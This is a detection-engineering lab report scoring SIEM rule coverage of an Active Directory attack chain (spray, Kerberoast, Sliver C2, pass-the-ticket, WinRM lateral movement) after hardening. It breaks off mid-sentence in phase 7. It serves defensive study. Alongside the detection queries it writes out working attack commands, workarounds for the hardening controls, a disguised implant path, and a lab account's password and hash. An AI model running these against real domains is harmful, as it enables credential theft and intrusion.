# v4 Coverage Matrix, part 3 - the same attack after hardening, 4 December 2026

[The verdicts](coverage-matrix.md) · before: [part 2, the hardening](coverage-matrix-2-hardening.md) · next: [part 4, with steady internet](coverage-matrix-4-step-9.md)

Step 7: what was predicted, and what happened when the attack was run again.

## Step 7 - the full re-run, predicted before it happens

Written on 11 Nov 2026, before the chain is run against the hardened estate. The point of writing
it now is that a prediction recorded afterwards is a description.

**Measurement method is unchanged and does not require enabling anything.** Every cell in this
project is measured by re-running the rule's SPL over the run's window, not by reading alert
history - that is how the benign baseline was measured and how the before column was. So the three
rules added on 10 November stay `enableSched = 0` and their cells are still measurable. The
no-changes-between-columns discipline holds.

### What each phase meets now that it did not before

| Phase | Control it now meets | Prediction | Confidence |
| ----- | -------------------- | ---------- | ---------- |
| 1 - enumeration | none | **unchanged**: structural gap, four layers hold evidence, nothing alerts | high - nothing in five bundles targets it |
| 2a - password spray | none new; the FGPP predates v4 | **unchanged**: `60205` fires, the spray rule does not | high |
| 2c - lockout | none | **unchanged** | high |
| 4a - Kerberoast | AES-only at lever 4 | **split**: a default-etype roast still succeeds and `#10` still catches it; an *explicit RC4 downgrade* is now refused by the KDC | medium - the roast's etype choice is the tool's, not ours |
| 5a/5b - C2 implant | **Defender, now forwarded from all three hosts** | **the implant may not survive at all.** Defender quarantined it on 22 Oct (`Trojan:Win32/Sabsik.EN.A!ml`) and on 6 Nov (`Trojan:Win32/Gracing.I`) - both times unseen by the SIEM. It is now visible. | **high that Defender acts, unknown whether the operator works around it** |
| 6 - Pass-the-Ticket | AES-only at lever 4, **plus** Protected Users | **should fail twice over**: `Rubeus asktgt` with an RC4 key has nothing to negotiate, and `SQLService` is in Protected Users so its NTLM fallback is refused too | medium-high - predicted, never measured |
| 7 - lateral WinRM | deliberately untouched | **unchanged and still unalerted** - the lane the plan kept open on purpose | high |
| 8 - LSASS dump | `RunAsPPL` on THEPUNISHER only | **asymmetric by design**: fails on THEPUNISHER, succeeds on SPIDERMAN, and Defender catches it on both - now visibly | high, measured three times already |
| 11/12 - exfil to `\\SPIDERMAN` | SMB closed in **both** address families | **the transfer cannot start.** Zeek records refused SYNs as `S0`; `Large Outbound Transfer` has nothing to return | high - measured directly on 10 Nov |

### The three predictions most worth being wrong about

**Defender may end the run early.** It has stopped this implant twice, three weeks apart, under two
different threat names. If it does so again the chain never reaches the later phases - a legitimate
result, and one that would leave several cells unmeasured rather than measured-as-silent. **Those
two outcomes must not be collapsed**, which is what the `M` and `→` marks exist for.

**Phase 6 is the only cell where prevention and detection were predicted to move together**, and
both predictions are untested. If Pass-the-Ticket fails, `#13` stays silent - and that silence will
mean *prevented*, not *missed*. The matrix now has three categories for that
(evidence erased, evidence written with no rule, rule fires) and this cell is the test of whether
they are distinguishable in practice.

**The NTLM fallback path is the one new thing to watch everywhere.** Bundle 4a showed that blocking
RC4 Kerberos pushes authentication onto NTLM, and nothing in the pack reads `4776` yet - the rule
exists but is unscheduled. Running its SPL over the run's window is the first real test of whether
it catches an attacker doing what the hardening pushed them into.

### Operational run plan - the order, the measurement, and the five things easy to miss

Written 11 Nov 2026, before the run. The attack commands come from the lab's own materials
(`v2/02_attack_playbook.md` and the v3 captures the phase register maps); this plan does not
re-author them. What is fixed here is the **order**, the **measurement per phase**, and the
**global rules** that keep the column comparable.

**Global rules, applied to every phase:**

1. **Capture the attack START timestamp** for each phase. Every measurement window is bounded from
   it and widened by **+1 h** for the HYDRA-DC clock skew this matrix documents. Correlate on
   content, never on exact host time.
   **Corrected 22 December:** the hour is HYDRA-DC's time zone, `FLE Standard Time` against the
   workstations' `Central Europe Standard Time`, not a skew, as
   [the 15 December note](coverage-matrix-2-hardening.md#the-instrument-that-works-is-on-the-sensor-not-the-host) records. A real
   lag does exist, in the hosts' firewall logs: the sum of the clock corrections since the last boot. A
   reboot before the run clears it, but it builds up again. On 22 December it was tens of seconds on the
   DC after a few hours and seven minutes on THEPUNISHER within half an hour, both inside the hour; see
   [the 22 December section](coverage-matrix-4-step-9.md#the-fifteen-seconds-are-in-the-log-not-in-a-clock).
2. **Spray uses `fcastle:Password1`** - the before-column account (6 Nov), not v3's
   `pparker:Password2`. Pass-the-Ticket stays `SQLService`; there is no account choice there.
3. **Phase 8 runs on BOTH hosts** - THEPUNISHER (has `RunAsPPL`, predicted to fail) and SPIDERMAN
   (no PPL, predicted to succeed). v3 ran only THEPUNISHER; the asymmetry is unmeasurable from one.
4. **N/E phases stay N/E** - phases 3 (LOLBin), 9b (SAM hive) and 9c (DCSync) were not in the before
   column, so running them now would break before/after symmetry. DCSync and the AMSI block that
   stopped it in v2 are owed a dedicated measurement, not folded into step 7.
5. **Every "silent" cell gets a population control** - the count of the event the rule reads, in the
   same window - because this column has already produced three zeros meaning three different things.
6. **The three unscheduled rules are measured by SPL over the window**, not by alert history:
   `#4776` (NTLM path), `5007` (Defender weakened), `1116/1117` (Defender detection). They are the
   whole point of the night's findings and must be read on this run.
7. **Record the implant's build time and hash** - a fresh Sliver build may evade Defender
   differently than the 6 Nov binary, which is a variable independent of the five bundles.

**The Defender contingency, decided in advance so the run is not improvised:** run with Defender
live. Measure its response as its own result - does `1116/1117` fire, and when. If it blocks the
implant *at launch* (it did **not** in the before column, so a launch-block is signature drift, not
a bundle), that prevents phases 6-12 from executing and leaves their **detection** cells unmeasured.
Only then, and only with the user's go, add a narrow declared Defender exclusion for the implant
path and re-run phases 5-12, marking those cells *"detection measured with Defender prevention
suppressed."* This separates *Defender prevents* from *the SIEM detects*, which are different
coverage questions, and keeps the signature-drift confound from erasing half the matrix.

**Per-phase measurement:**

| Order | Phase | Source of events | What is measured | Prediction |
| ----- | ----- | ---------------- | ---------------- | ---------- |
| 1 | 1 recon (`kerbrute userenum`) | Kali → DC, no implant | `#11` on `4768` `0x6` + control | silent, structural - `0x6` is never written by this DC |
| 2 | 2 spray (`fcastle:Password1`) | Kali → DC | `#5`, `#6`, `#12`, Wazuh `60205`, **`#4776`** | `60205` fires, spray rule silent, lockout fires-but-unusable; watch NTLM fallback |
| 3 | 4a Kerberoast | Kali → DC | `#3` (RC4) + control, `#4` (etype-agnostic) | `#3` **structurally silent** (SQLService has no RC4 key), `#4` fires |
| 4 | 5a/5b implant + C2 | Kali hosts implant; THEPUNISHER runs it | `#2`, `#14`, **`1116/1117`**, **`5007`** | beacons fire; Defender detects/acts - see contingency |
| 5 | 6 Pass-the-Ticket (Rubeus RC4) | implant on SPIDERMAN | **`#13`** (now `4768`+`4769`), and whether the TGT is issued at all, **`#4776`** | request **fails** at lever 4; no `0x17`, `#13` silent = *prevented*; watch NTLM |
| 6 | 7 WinRM lateral | implant SPIDERMAN→THEPUNISHER | Zeek `conn.log` 5985 (Sigma logic as SPL) | **succeeds, unalerted** - the lane 3b kept open; a failure is a regression |
| 7 | 8 LSASS, **both hosts** | implant on each | `#10` (EID 10 `GrantedAccess`) + `1116/1117` | THEPUNISHER **fails** (PPL), SPIDERMAN **succeeds**; `#10` measured on both |
| 8 | 10 persistence (`Register-ScheduledTask`) | implant on THEPUNISHER | `#9` on `4698`, Wazuh `60228` | fires - nothing in five bundles touches task creation |
| 9 | 11/12 exfil, **both paths** | internal SMB + outbound C2 | `#15` on each path | internal SMB to SPIDERMAN **blocked** (Zeek `S0`); outbound C2 to `.133` **still open and detectable** |

**The attacker's own etype choice interacts with AES-only - a second contingency, found on review.**
`kerbrute` and `Rubeus asktgt /password` request RC4 pre-authentication. Against the lever-4 KDC
they receive `KDC_ERR_ETYPE_NOSUPP` (`0xE`) - already seen on `Guest` in the v3 spray, un-hardened.

- **Phase 6 (Rubeus):** this is the *intended* result - the RC4 request fails, which is the whole
  prediction. The Rubeus call must match v3 (RC4, no `/aes256`) or the before/after is not clean.
- **Phases 1-2 (kerbrute):** here it is a hazard. If kerbrute offers only RC4, AES-only may stop it
  **recovering `fcastle:Password1` at all**, which would stall the chain at phase 2. That is itself a
  prevention finding - *"AES-only incidentally breaks an RC4-only credential-discovery tool"* - but
  it must not erase the downstream detection measurement. Because the credentials are already known
  from the before run, the resolution is: measure whether the spray still recovers the account
  (testing the tool under AES-only) and whether the detection fires; if the tool returns `0xE` and
  recovers nothing, record the prevention and **continue with the known credentials** so phases 4a
  onward still execute and their detection cells are still measured.

This is the same prevention-versus-detection split as the Defender contingency, one layer earlier in
the chain, and it is the reason the spray phase measures `4771` failure codes (`0x18` bad-password
vs `0xE` etype-refused) rather than a bare `4771` count.

**Cross-bundle regression watch, for the whole run:** the targeted per-bundle runs could not see a
bundle breaking a detection it has no obvious relationship to. This is the run that can. Any cell
that goes silent where no bundle targets it - a Zeek parse lost to a protocol change, a Sysmon event
suppressed - is a regression and gets its own line, not a shrug.

### What the operator runs, and what is measured

The attack half comes from the lab's own materials; this document does not restate it. The
measurement half is fixed in advance, per phase: the rule's SPL over the run's window, plus the
population control that proves the events the rule reads exist in that window. **Every cell gets
both**, because this column has already produced three zeros that meant three different things.

## After-run (step 7), measured 4 Dec 2026 - the fresh full re-run

Built only from live outputs of this run, cell by cell. The earlier 13 Nov partial was reconstructed
from memory and reverted; nothing here is carried from it. Pre-flight confirmed the estate still hard
and clean after the gap: AES lever 4 `= 24`, firewall `Block`, `RunAsPPL = 1` on THEPUNISHER and
absent on SPIDERMAN, no `\Updater` task and no leftover binaries on either workstation, all five
sources flowing, Kali on `.133`. The three rules added 10 Nov remain repo-only (not on the instance),
so their cells are measured by running their SPL by hand. Attacker is `192.168.182.133`.

**Clock:** Zeek `_time` lands at real time (the recon landed at `00:36:44`, matching the Kali clock);
the Windows `_time` behaviour is confirmed on phase 2, where Kerberos failures actually appear.

### Phase 1 - recon, `#11`: ✗ silent, structural - demonstrated

`kerbrute userenum` from `.133`, 00:36:44, 59 usernames, **1 valid (`administrator`)** - parity. Ran
under AES-only with **no `0xE`**: contingency 2 does not trigger for recon.

Windows: **no `4768`, no `4771`, no `0x6`** from `.133`. Silent, and the zero is demonstrated - Zeek
caught every request the SIEM missed:

| orig | resp | AS-REQs | distinct clients | DC response |
| ---- | ---- | ------- | ---------------- | ----------- |
| `192.168.182.133` | `.135` | 59 | 59 | `KDC_ERR_C_PRINCIPAL_UNKNOWN` (fakes) + `KDC_ERR_PREAUTH_REQUIRED` (`administrator`) |

Before = after: nothing in five bundles targets recon, and the DC still does not write `4768` `0x6`
for a no-preauth AS-REQ.

**Background noted, not contamination - cause since confirmed.** The same window shows `.138 → .135`,
5 AS-REQs, one unknown principal, at `00:33` - three minutes before the recon. The source is SPIDERMAN,
and the operator confirms it was their own: a failed attempt to open an elevated PowerShell on SPIDERMAN
under a DC account (the `hydra-dc` login), which is why an unknown principal appears. It is operator
activity, not the attacker and not a lab artifact, and it does not touch `#11` (different source).

| Cell | Before | After (step 7) | Mark |
| ---- | ------ | -------------- | ---- |
| `#11` Kerbrute Enum | ✗ silent, structural | ✗ silent, structural - demonstrated | M |

### Phase 2 - spray, `#6`: ✓ fires · `#5`: ✗ silent (below threshold) · `#4776`: no fallback

`kerbrute passwordspray` from `.133`, 00:40:59-00:41:00, the 7-name list, one password (`Password1`).
One valid: **`fcastle:Password1`** - parity. **No `0xE`** anywhere in the result, so the spray stayed on
AES Kerberos and did not downgrade to NTLM.

Windows `4768`/`4771` from `.133` (landed `00:41:01`, real `_time` - this is what confirms the Windows
clock for the run):

| EventCode | code | Account | count |
| --------- | ---- | ------- | ----- |
| `4768` | `0x0` | `fcastle` | 2 |
| `4771` | `0x18` | `Administrator` | 2 |
| `4771` | `0x18` | `SQLService` | 2 |
| `4771` | `0x18` | `pparker` | 2 |

**Population control.** Seven names sprayed; the three *existing* accounts with the wrong password wrote
`4771` `0x18` (Administrator, SQLService, pparker), the one with the right password wrote `4768` `0x0`
(fcastle), and the non-existent names (frankcastle, peterparker) and the disabled Guest produced nothing
in-window. Measured failure population: exactly 3 distinct accounts from one source.

`#6` Spray Success - its transaction groups by source IP and needs both a `4768` `0x0` and a `4771` in
the same 10-minute window with `eventcount>5`. The `.133` transaction holds 8 events (six `4771`, two
`4768` `0x0`), both codes present → **fires**. Parity with before.

`#5` Password Spray - counts distinct `4771` (`0x18`/`0xE`) accounts per 5-minute bucket per source,
threshold `≥5`. Measured 3 `< 5` → **silent**, and not because the rule is broken: the spray list is
smaller than the threshold. Same imprecision noted before - the threshold is uncalibrated against a
realistic small spray. Parity.

`#4776` NTLM path (repo-only, run by hand) - the window holds exactly one `4776`: `Administrator` `0x0`.
Because `administrator` is a watched account, the rule as written **would return this row** (its filter
keeps a watched-account NTLM success). But it is a single background NTLM success, not spray traffic:
kerbrute speaks Kerberos, and the spray's own auth is the Kerberos `4768`/`4771` above with no `0xE`.
Two separate facts, both kept: **(a)** the spray did **not** fall back to NTLM - AES-only (lever 4) did
not erase its Kerberos evidence, so `#5`/`#6`/`#13` keep their population; **(b)** there is one
background NTLM-as-`Administrator` success in the environment that this rule would surface - a
calibration candidate for step 8, not an attack from this run.

| Cell | Before | After (step 7) | Mark |
| ---- | ------ | -------------- | ---- |
| `#5` Password Spray | ✗ silent, below threshold | ✗ silent, below threshold (3 `< 5`) | M |
| `#6` Spray Success | ✓ fires | ✓ fires | M |
| `#4776` NTLM Path | n/a (repo-only) | no spray fallback; 1 background NTLM success surfaced | M |
| Wazuh `60205` | ✓ fires (16 failures in six seconds) | ✗ silent ([25 failures, in two bursts eleven minutes apart](coverage-matrix-5-after-the-runs.md#60205-silent-in-step-7-and-its-false-positives-counted), added 26 Dec) | M |

### Phase 2c - lockout, `#12`: ✓ fires, output still unusable - parity

`kerbrute bruteuser` against `tstark` from `.133`, 00:52:26-27. The account locked. Two counts of the
same event disagree, and the disagreement is the finding:

| source | what it reports |
| ------ | --------------- |
| kerbrute (attacker) | "Tested 4 logins", safe-mode abort - reads as locked after ~2 attempts |
| DC Security log (authoritative) | **7** `4771` for `tstark`: **5 × `0x18`**, then **2 × `0x12`** |

The DC log is authoritative: five bad-password failures (`0x18`) tripped the lockout, two further
requests returned `KDC_ERR_CLIENT_REVOKED` (`0x12`). So the threshold is **5**. kerbrute under-counted
its own traffic - safe-mode aborts *its* accounting on the first revoked response, but packets already
sent were processed and logged. (This corrects an in-run guess of a "~2-3" threshold read off kerbrute;
the defender's log says 5.) ~~The spray lists also differ between columns: the before-run sprayed `tstark`
too, so its badPwdCount was already non-zero before `bruteuser`; this run did not spray it, so~~ The five
`0x18` are a clean read of the threshold. (Corrected 28 December 2026: the before run did not spray `tstark` either.
[Its seven names](hunts/HUNT-01-spray-without-the-4771-count.md) do not include it.)

`4740` fired once at `00:52:27` (real `_time` - parity with phase 2's clock). Scoring `#12`:

| query | result |
| ----- | ------ |
| `#12` as shipped - `table Target_User_Name Caller_Computer_Name` | one row, **both columns blank** |
| correct field - `Account_Locked_Out_Name` | **`tstark`**; `Caller_Computer_Name` still blank; `Account_Name` multivalue `HYDRA-DC$`+`tstark` |

Same defect as the before column, re-confirmed: `#12` fires and tables two empty columns. The locked
principal lives in `Account_Locked_Out_Name` (the Splunk Add-on's field), and `4740` **cannot attribute
the lockout to a source** - the spray came from `.133` and the event does not say so. The usable lockout
alert remains Wazuh `60115`, as the before column documents. One minor difference: the before-run logged
**two** `4740` for one lockout, this run logged **one** - it does not change the verdict.

The rule name still says "(post FGPP)" and its description "absent pre-hardening." This run re-confirms
that premise is false - lockout was in force before and after, so the before/after is parity, not a
hardening gain. That text is a step-8 description fix (logic frozen).

| Cell | Before | After (step 7) | Mark |
| ---- | ------ | -------------- | ---- |
| `#12` Verify Account Lockout | ✓ fires, output unusable | ✓ fires, output unusable (one `4740`, `tstark` in `Account_Locked_Out_Name`) | M |

### Phase 4a - Kerberoast, `#3`: ✗ silent (by design) · `#4`: ✓ fires · `#13`: ✗ silent - parity on detection, delta on execution

Ran fresh at 02:34 from `.133`. The three detection cells come out identical to the before column -
`#3` silent, `#4` fires, `#13` silent - and the finding is upstream of all three: **the default way to
run this attack failed twice before a ticket was ever issued, and each failure is a hardening control
working.**

**The default one-liner no longer runs.** `impacket-GetUserSPNs 'MARVEL.LOCAL/fcastle:Password1'
-request` does an NTLM LDAP bind, and fcastle is in Protected Users, which refuses NTLM. The bind
returns `0xC000006E`, measured on the DC at 02:13:03:

| EventCode | account | result |
| --------- | ------- | ------ |
| `4776` | `fcastle` | `0xC000006E` (`STATUS_ACCOUNT_RESTRICTION`) |
| `4625` | `fcastle` | `0xC000006E` |

This is the exact pair the [owed `4776` rule](coverage-matrix-5-after-the-runs.md#still-owed-to-this-matrix) is written for, now observed
as a live attacker step and not only a predicted population. In the before column the same command
bound over NTLM and returned the hash directly; between the columns fcastle was placed in Protected
Users, which is a genuine hardening delta, not a measurement artefact.

**The Kerberos-bind adaptation then hit a second control.** Re-running with a TGT (`getTGT` +
`GetUserSPNs -k`) still failed, this time on impacket's `getMachineName()` step, which SMBs to the DC
to resolve its hostname. SMB is closed:

```
for p in 88 389 445; do timeout 3 bash -c "echo > /dev/tcp/192.168.182.135/$p"; done
88 open · 389 open · 445 closed/filtered/timeout
```

Kerberos and LDAP answer, SMB does not. Supplying the DC name directly with
`-dc-host HYDRA-DC.MARVEL.LOCAL` skips the lookup and the roast completes. So the default
`impacket-GetUserSPNs user:pass` fails, and the working command is `getTGT` then
`GetUserSPNs -k -no-pass -dc-host <fqdn>` - two adaptations, each forced by a control, each leaving its
own trace before a ticket exists.

**What the completed roast produced, measured three ways so the impacket version drift does not matter.**
The ~~before run~~ v3 run used impacket `0.14.0.dev0` and this one `0.13.1` (corrected 28 December 2026: what the before run
used [was never written down](coverage-matrix-2-hardening.md#the-gap-this-exposes-which-is-the-more-useful-half)); rather than infer the etype across
that drift, it was read off the wire, the hash, and the DC event, which agree:

| source | reading |
| ------ | ------- |
| TGS-REP hash | `$krb5tgs$18$SQLService$MARVEL.LOCAL$...` - `18` = AES-256 |
| tshark on the live capture | AS-REQ etype `18`, TGS-REQ `18` - no `23` (RC4) packet; one `KRB-ERROR 25`, the benign pre-auth-required round |
| DC `4769` (below) | `Ticket_Encryption_Type=0x12` = AES-256 |

The SPN recovered is `HYDRA-DC/SQLService.MARVEL.local:60111`, and SQLService is itself in Protected
Users, so an AES service ticket is what the account can issue in the first place.

**Scoring, 02:34 window.** `#3` and `#13` both key on RC4, so the one query that settles both asks
whether any RC4 service or TGT ticket exists:

```
index=* (EventCode=4768 OR EventCode=4769) Ticket_Encryption_Type="0x17"
    Service_Name!="krbtgt*" Service_Name!="*$" earliest=-30m
```
> No results found.

Not one `0x17` in the window. `#3` (RC4 service ticket) and `#13` (RC4 in `4768`/`4769`) are both
silent, and both silences are correct: the roast was AES and no RC4 was requested, so there is nothing
for either to return. (The before column's `#13` had an RC4 `0x17` to catch, from the Pass-the-Ticket
step. That step is phase 6 and has not run in this pass, so the `#13` comparison completes only when
phase 6 does.)

> **Corrected 28 December 2026: this query settles `#3` only.** `Service_Name!="krbtgt*"` leaves out every `4768`, so it
> could not have shown an RC4 TGT. The verdict on `#13` stands on two other readings: both TGTs of `fcastle` were `0x12`
> (below), and the capture holds no `23`.

`#4` is etype-agnostic and is the rule that has to catch an AES roast:

```
index=* EventCode=4769 Service_Name="SQLService" earliest=-30m
| table _time Account_Name Service_Name Ticket_Encryption_Type Ticket_Options Client_Address Failure_Code
```

| _time | Account_Name | Service_Name | Ticket_Encryption_Type | Ticket_Options | Client_Address | Failure_Code |
| ----- | ------------ | ------------ | ---------------------- | -------------- | -------------- | ------------ |
| 02:34:54 | `fcastle@MARVEL.LOCAL` | `SQLService` | `0x12` | `0x40810010` | `::ffff:192.168.182.133` | `0x0` |

One row, and it is the roast: the attacker host requesting a user-held SPN, AES-encrypted, which is
exactly what `#3` cannot see. The `::ffff:` address form is the one `#4`'s allowlist is written in
(`::ffff:192.168.182.137`/`138`), so the allowlist correctly does not suppress `.133`. The TGT behind
it is AES too - `4768` for `fcastle` at 02:34:53 and 02:21:28, both `0x12`, both `Result_Code=0x0` -
Protected Users forcing AES on the AS exchange as well.

**The column verdict: parity on detection, delta on execution.** The roast's service ticket was AES in
both columns, so the etype the rules see did not change and neither did their verdicts. Hardening did
not make the roast more detectable; it made it harder to run and noisier getting there - the default
path now emits a `4776`/`4625` block and a dead SMB connection before any ticket is issued.

| Cell | Before | After (step 7) | Mark |
| ---- | ------ | -------------- | ---- |
| `#3` Kerberoasting RC4 Service Ticket | ✗ silent - by design, the roast was AES | ✗ silent - by design, zero `0x17` in the window | M |
| `#4` Kerberoasting User-SPN (etype-agnostic) | ✓ fires | ✓ fires - one row, `fcastle@.133` → `SQLService`, `0x12` | M |
| `#13` RC4 Anomaly | ✗ silent - nothing to anomaly on yet | ✗ silent - no `0x17`; PtT (phase 6) not yet run | M |

### Phase 5 - Sliver C2 implant, `#2`: ✓ fires · `#14`: fingerprint holds, threshold slipped by the session

Run 03:40-03:52. It took three attempts to land a working beacon, and the two that failed are the finding.

**The October implants cannot establish C2 against the current server.** Every surviving Sliver
artifact on the attacker host is v3-era (October): the build DB's last entry is 14 Oct, the server last
started 30 Oct, and `find` turns up no November binary. The `implants` table still lists them
(`STEADY_HEIGHT` and seven others, `mtls://.133:443`), so the names survive, but the running server has
since been upgraded to a yamux-framed mTLS and rejects the legacy protocol. Reusing the 6 Nov binary -
recovered as `MicrosoftEdgeUpdate.exe` (`0e750f0c`), per the before-run notes a copy of the
`STEADY_HEIGHT` build - on SPIDERMAN: the process **runs** (Defender does not block it) and reconnects
every ~60 s, but no session forms. The server log carries the matching rejection from `.137` on 30
October:

```
WARN [c2/mtls.go:164] Rejecting legacy mtls connection (missing yamux preface) from 192.168.182.137
```

so the incompatibility predates tonight, and the live `.138` attempt shows the same symptom (connects,
no session, ~60 s retries). This is the second version-drift this matrix measures through after phase
4a's impacket `0.14`-vs-`0.13`: the interface that lists the build (`implants`) is not the one that
holds the protocol (the running server), so a build is present and un-runnable at once.

**It also settles the phase-5 provenance left open in the before column.** The before-run built no
Sliver implants - it reused these October ones - and by 30 October the server already spoke yamux, which
is worth carrying into any reading of the before column's C2 evidence.

> **Corrected 28 December 2026: the file tried here is not the one that carried the 6 November sessions.** Those ran from
> `C:\Temp\GlobalProtect_Update.exe` on both hosts, [for 13.8 and 9.2 hours](coverage-matrix-5-after-the-runs.md#both-c2-rules-fired-on-reconnects-and-neither-saw-a-session),
> so that file did reach this server. `MicrosoftEdgeUpdate.exe` is the one [delivered at
> 16:24](coverage-matrix-5-after-the-runs.md#the-1624-session-delivered-an-implant-and-nothing-was-collected), which Defender removed. What is measured above is that one October
> build no longer connects, and not that none does. When the file that did connect was built is not on record.

**The working build is fresh, and Defender passed it.** A new `generate` (implant `ALIVE_DONKEY`,
`d8fd2cf7`, 34.5 MB, built 03:49, `mtls://.133:443`, symbol obfuscation on) delivered to
`C:\Temp\GlobalProtect_Update2.exe` and run as `SPIDERMAN\peterparker` checked in at 03:52:03 (session
`259527dd`). Defender, real-time on at signature `1.463.226.0`, blocked neither the write, the launch,
nor the beacon - no `1116`/`1117` in the window - which answers the before column's open Defender
variable for a fresh build: it is not caught on this signature set. Both the legacy and the fresh binary
ran unblocked.

**`#2` fires, and robustly.** Sysmon `EventCode=3` from a user-writable path, both processes to
`.133:443`:

| app (under `C:\Temp\`) | connects | window | verdict |
| ---------------------- | -------- | ------ | ------- |
| `GlobalProtect_Update.exe` (legacy, no C2) | 10 | 03:40:37-03:49:56 | true positive |
| `GlobalProtect_Update2.exe` (live session) | 1 | 03:52:05 | true positive |

The legacy implant's churn (10 one-minute connects) clears `beacons > 5`, so `#2` fires on SPIDERMAN.
The live session's single connect does **not** clear the threshold on its own - the same reason
THEPUNISHER stays out of the before column once the shipped `| where beacons > 5` is applied
(corrected 26 Dec 2026; the table above is threshold-less). It also fires on the **failed** legacy
implant: `#2` keys on a user-writable process reaching the network, not on C2 success.

**`#14`'s fingerprint survived the upgrade; the threshold is what the session slips.**

```
source="*ssl.log*" ... orig_h=.138 resp_h=.133 | stats count by ja4
```
| ja4 | count |
| --- | ----- |
| `t13i131000_f57a46bbacb6_e5728521abd4` | 11 |

One fingerprint, and it is the one the rule hardcodes - **no JA4 drift**. The yamux upgrade changed the
application framing, not the TLS ClientHello, so the fresh implant fingerprints identically to the
October ones; the rule would catch a beacon built with the current Sliver, and the fingerprint is not
the gap. The count is. The 11 handshakes that clear `count > 5` decompose into ~10 from the **dead
legacy implant's** rejected reconnects - each completes its TLS handshake before the yamux check, so it
carries the fingerprint - and **1** from the live session. The intended attack, an interactive mTLS
session, makes a single handshake, below threshold. The before column's SPIDERMAN fired on 11 handshakes
at a 30 s interval, i.e. on periodic beaconing; a clean interactive session does not beacon and does not
clear the count. So `#14`'s firing in this window rode on our own compatibility-test churn, and the
honest reading for the intended attack is that an interactive session **slips the threshold** while
matching the fingerprint. No fresh beacon was run to force the count up: the no-drift result already
establishes the rule would fire on one, so manufacturing the handshakes would measure nothing new.

| Cell | Before | After (step 7) | Mark |
| ---- | ------ | -------------- | ---- |
| `#2` C2 Beacon from User-Writable Path | ✓ fires (SPIDERMAN) | ✓ fires (SPIDERMAN) - on the legacy implant's churn (>5 connects); the live session's single connect is below `beacons > 5`, same as `#14` | M |
| `#14` Sliver C2 Beacon by JA4 | ✓ fires on SPIDERMAN (11 handshakes, 30 s beacon) | fires in-window (11 > 5) but on legacy churn; intended session = 1 handshake, below threshold; **no JA4 drift** | M |

> **Added 26 December 2026.** The before column turns out to be the same story and not a contrast to it: its
> 11 handshakes were [two copies of the implant failing to stay connected](coverage-matrix-5-after-the-runs.md#both-c2-rules-fired-on-reconnects-and-neither-saw-a-session) and not periodic beaconing at 30 s.

Two findings carry past the cells. **The JA4 rule is version-robust where the implants are not** - the
same Sliver upgrade that stranded every October implant left the fingerprint unchanged, so the network
rule aged better than the C2 it detects. And **a beacon rule keyed on handshake volume is slipped by an
interactive session**: the stealthier C2 mode produces one handshake, and `count > 5` needs a beacon.
That is a property of the rule worth stating next to its firing, not a hardening result and not a drift.

### Phase 6 - Pass-the-Ticket: no coverage, same as before - and a clean three-step trace behind the silence

Run 13:04-13:22 from the SPIDERMAN session. The before column's finding was "no rule in any layer." This
run reproduces that finding and adds the mechanism: the request was tried three ways, two blocked, one
succeeded, and the two blocks are both logged - just not by anything built to read them as an attack.

**RC4, as Rubeus defaults to, is refused before any credential check.**

```
execute-assembly Rubeus.exe asktgt /user:SQLService /password:... /ptt
[X] KRB-ERROR (14) : KDC_ERR_ETYPE_NOTSUPP
```

DC: `4771`, `SQLService`, `Failure_Code=0xE`, from `.138`, 13:04:25. Lever 4 rejects the encryption type
at the protocol level, before the KDC evaluates whether the password is even right.

**AES, the adaptation, failed too - but not from the hardening.** `/enctype:aes256` got past the etype
check and into real pre-auth, and failed there:

```
[X] KRB-ERROR (24) : KDC_ERR_PREAUTH_FAILED
```

DC: `4771`, `SQLService`, `Failure_Code=0x18`, from `.138`, 13:05:01 - the same failure code `#5`'s spray
rule watches for, from a single account, which does not clear its `unique_users>=5` threshold.

**Cross-tool check, because Rubeus's own failure does not mean the credential is wrong.** Rubeus prints
the NTLM hash it derived (`F4AB68F27303BCB4024650D8FC5F973A`); computed independently
(`MD4(UTF-16LE("MYpassword123#"))`) it matches exactly, so the password reached the tool intact. The
AES256 failure is therefore Rubeus v1.6.4 deriving the wrong salt for this account, not a blocked
credential. `impacket-getTGT` with the same password, same account, succeeded outright:

```
impacket-getTGT -dc-ip 192.168.182.135 'MARVEL.LOCAL/SQLService:MYpassword123#'
[*] Saving ticket in SQLService.ccache
```

DC: `4768`, `SQLService`, `0x12` (AES256), `Result_Code=0x0`, from `.133`, 13:22:24. This is the same
shape as phase 4a's `-dc-host` workaround: the default tool call fails, and the failure is the tool's,
not the control's, so a second tool completes the step. No `4776`/`4625` anywhere in this sequence - the
whole exchange, successful and failed alike, stayed Kerberos-only.

**The ticket was then actually passed, not just acquired.** `ticketConverter.py` to `.kirbi`, uploaded to
`C:\Temp`, `Rubeus ptt /ticket:<path>` from the SPIDERMAN session: `[+] Ticket successfully imported!`.
`klist` confirms it sitting in `peterparker`'s logon session (`LUID 0x6e788`) as `SQLService`'s TGT,
survives the implant reconnecting (same LUID, new C2 session) because the ticket lives in the OS logon
session, not the implant process. **The 4-hour window - `13:22:24` to `17:22:24` exactly - is Protected
Users' enforced TGT lifetime cap, doing its job.** The import itself is a local LSA call and touches no
network, so it is invisible to the DC by construction - the only trace of this phase is the acquisition
sequence above, not the injection.

One unexplained item, noted rather than chased: `klist` also showed a second cached ticket, `administrator
@ MARVEL.LOCAL` for `cifs/HYDRA-DC`, `ok_as_delegate`, issued 03:23:46 the same morning - not ours, origin
unknown, left for a dedicated look rather than folded into this measurement.

> **Answered 29 December 2026.** Windows asked for it, with a password of `administrator` that [is saved on the
> workstation](coverage-matrix-5-after-the-runs.md#the-password-of-the-domain-administrator-was-saved-on-both-workstations).

| Cell | Before | After (step 7) | Mark |
| ---- | ------ | -------------- | ---- |
| Pass-the-Ticket (no shipped rule, any layer) | attack confirmed; nothing alerts | attack confirmed (AES, via a second tool after two failed attempts); nothing alerts | M |

### Phase 7 - WinRM lateral movement: logic matches, still not deployed - parity

Immediately after the PtT import, from the same SPIDERMAN session:

```
execute -o powershell.exe -Command "Invoke-Command -ComputerName THEPUNISHER -Authentication Kerberos -ScriptBlock { whoami; hostname }"
marvel\sqlservice
THEPUNISHER
```

SQLService's injected ticket authenticated a remote command on THEPUNISHER with no password entered on
that host at all - lateral movement on the stolen ticket, confirmed by the remote shell's own identity.

**DC and network, both clean reads.** `4769` for `SQLService@MARVEL.LOCAL`, `Service_Name=THEPUNISHER$`
(the HOST SPN WinRM authenticates against), `0x12` AES256, `Result_Code=0x0`, from `.138`, 13:52:26 - no
